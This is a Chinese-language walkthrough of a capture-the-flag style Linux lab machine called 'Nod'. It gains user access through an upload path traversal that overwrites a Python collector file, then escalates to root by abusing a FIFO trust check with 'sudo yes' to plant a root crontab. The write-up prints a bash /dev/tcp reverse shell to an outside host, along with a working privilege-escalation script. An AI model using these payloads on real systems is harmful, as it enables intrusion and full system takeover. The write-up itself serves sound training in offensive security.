靶机：Nod
作者：倒春寒 (QQ: 2455737890)
靶机ID: 842
系统：Linux
难度：Easy
测试：群主 , 111
# user
先nmap扫描
```bash
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
```
登陆查看
## 目录穿越
可以上传文件，传输一个看一下
![[Pasted image 20261205183947.png]]
看了一圈，发现其实上传文件的服务是通过/api/ingest服务提供的
尝试目录穿越
先更改filename为../一个文件尝试
```
------WebKitFormBoundary6wQyCy9hfrWRpDge
Content-Disposition: form-data; name="bundle"; filename="../downloaded-image.png"
Content-Type: image/png

```
发现没有任何反应
可能是写到了没有权限的地方导致的崩溃，换一个方向重试
换一个包发一下
```
------WebKitFormBoundary6wQyCy9hfrWRpDge
Content-Disposition: form-data; name="bundle"; filename="/tmp/1.png"
Content-Type: image/png
```
直接发送绝对路径，发现可以上传通过
说明可以目录穿越，只需要知道绝对路径就可以直接覆盖文件
问题是不知道传输的目录
重新看一下之前发的包，发现/api/status这个服务说明了地址
```json
{"host": "nod", "service": "relay", "version": "1.4.2", "uptime": 223, "started_at": "2026-12-05T10:46:35Z", "collectors": [{"name": "health", "path": "/opt/relay/collectors/health.py", "state": "ok"}], "queue": {"used": 3275215, "cap": 67108864, "batches": 1, "last": "2026-12-05T10:48:43Z"}}
```
从中可以看出来，/opt/relay/collectors这个路径存在
然后直接从8080端口开的服务里面看前端
```js
<title>Nodes · nod relay</title>
<link rel="stylesheet" href="/static/style.css">
</head>
<body>
```
这个引用说明存在/static这个路径
直接尝试一下/opt/relay/static这个路径存不存在
```
HTTP/1.0 200 OK
Server: relay/1.4.2 Python/3.14.10
Date: Sat, 05 Dec 2026 10:53:10 GMT
Content-Type: application/json
Content-Length: 67

{"ok": true, "stored": "/opt/relay/static/1.png", "bytes": 3275215}
```
成功，说明存在这个文件夹
所以知道了父目录地址是/opt/relay
## RCE
/node页面是检查状态的代码，看一下里面的判断是怎么判断的
```js
    state.className = c.state === "error" ? "dim" : "ok";
```
发现是直接检查
因为py文件读取文件和列出目录都不会产生状态
所以看出来这个服务应该是直接诶加载执行看一下
所以只需要覆盖这个文件就能够执行代码

小小写一个代码覆盖一下`/opt/relay/collectors/health.py`文件尝试一下
```python
import os
os.system("(id) > /opt/relay/static/rce.txt 2>&1")
def collect():
    return {"name": "health", "state": "ok"}
```
直接去看文件，但是很可惜，没有文件
说明这个health没有起来，跑得是没有更新的文件

下一个问题是怎么让进程重启
回忆一下之前的崩溃，我们在写../../的时候穿越进了一个不可以写的目录
回去重新发一下这个包尝试一下
好了，服务崩掉了
现在直接写进反向shell的文件就行了
```python
import os
os.system("bash -c 'bash -i >& /dev/tcp/192.168.0.139/4444 0>&1'")
def collect():
    return {"name": "health", "state": "ok"}
```
获取获取了user权限

# root
先sudo看一下
```bash
7r1umphk@nod:~$ sudo -l
sudo -l
Matching Defaults entries for 7r1umphk on nod:
   
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for 7r1umphk:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User 7r1umphk may run the following commands on nod:
    (root) NOPASSWD: /usr/bin/yes
```
没有提权能力
看一下进程树
```bash
2171  1  root  supervise-daemon relay ... /usr/local/sbin/relay-launch --

15572 2171 7r1umphk  python3 /opt/relay/relay.py
```
`/usr/local/sbin/relay-check`这个文件是root运行的
```sh
HANDOFF=/run/relay/handoff.pipe
TMP=/run/relay/handoff.tmp
ME=$$

exec 3<>"$HANDOFF"

trusted=no
i=0
while [ "$i" -lt 3 ]; do
        sleep 1
        trusted=$( exec 3<&-
                for d in /proc/[0-9]*; do
                        [ "${d#/proc/}" = "$ME" ] && continue
                        for f in "$d"/fd/*; do
                                [ "$(readlink "$f" 2>/dev/null)" = "$HANDOFF" ] || continue
                                euid=$(sed -n 's/^Uid:[[:space:]]*[0-9]*[[:space:]]*\([0-9]*\).*/\1/p' "$d/status" 2>/dev/null)
                                if [ "$euid" = 0 ]; then
                                        echo yes
                                        exit 0
                                fi
                        done
                done
                echo no )
        [ "$trusted" = yes ] && break
        i=$((i + 1))
done

if [ "$trusted" != yes ]; then
        exec 3<&-
        exit 0
fi

dest=
: > "$TMP"
while IFS= read -r -t 5 l <&3; do
        l=$(printf '%s' "$l" | tr -d '\r')
        [ "$l" = "." ] && break
        if [ -z "$dest" ]; then
                dest=$l
        else
                printf '%s\n' "$l" >> "$TMP"
        fi
done
exec 3<&-

[ -n "$dest" ] || { rm -f "$TMP"; exit 0; }

case "$dest" in
        /*) ;;
        *) rm -f "$TMP"; exit 0 ;;
esac

install -D -m 0440 -o root -g root "$TMP" "$dest" || { rm -f "$TMP"; exit 0; }
rm -f "$TMP"
```
看一下，这个服务有问题，校验只看是否有root进程打开了fifo，而sudo -n /usr/bin/yes这个服务创建了一个euid=0的服务，刚好满足
所以只需要让sudo的子进程持有写端就可以满足校验
```python
import os, subprocess, time
PIPE = "/run/relay/handoff.pipe"
data = (b"/etc/crontabs/root\n"
        b"* * * * * /bin/sh /tmp/fix.sh\n"
        b".\n")

# 1) 等 relay-check 打开 fifo（有读端时非阻塞 open 才成功）
wfd = None
while not wfd:
    try: wfd = os.open(PIPE, os.O_WRONLY | os.O_NONBLOCK)
    except OSError: time.sleep(0.05)

# 2) 起一个 root 进程持有 fifo
subprocess.Popen(["/usr/bin/sudo", "-n", "/usr/bin/yes"],
                 stdout=subprocess.DEVNULL, stderr=wfd, close_fds=True)
os.close(wfd)
time.sleep(0.4)

# 3) 灌 payload
fd = os.open(PIPE, os.O_WRONLY | os.O_NONBLOCK)
os.write(fd, data); os.close(fd)
```

时序：后台跑脚本 → 触发 relay 崩溃重启 → `relay-launch` → `relay-check` 打开 fifo → 脚本检测到读端、拉起 `sudo yes`、写入 payload → relay-check 扫描 `/proc` 命中 root 的 sudo → `trusted=yes` → 读 payload → `install` 到 `/etc/crontabs/root`。
上传以后再触发一下重启，就行了
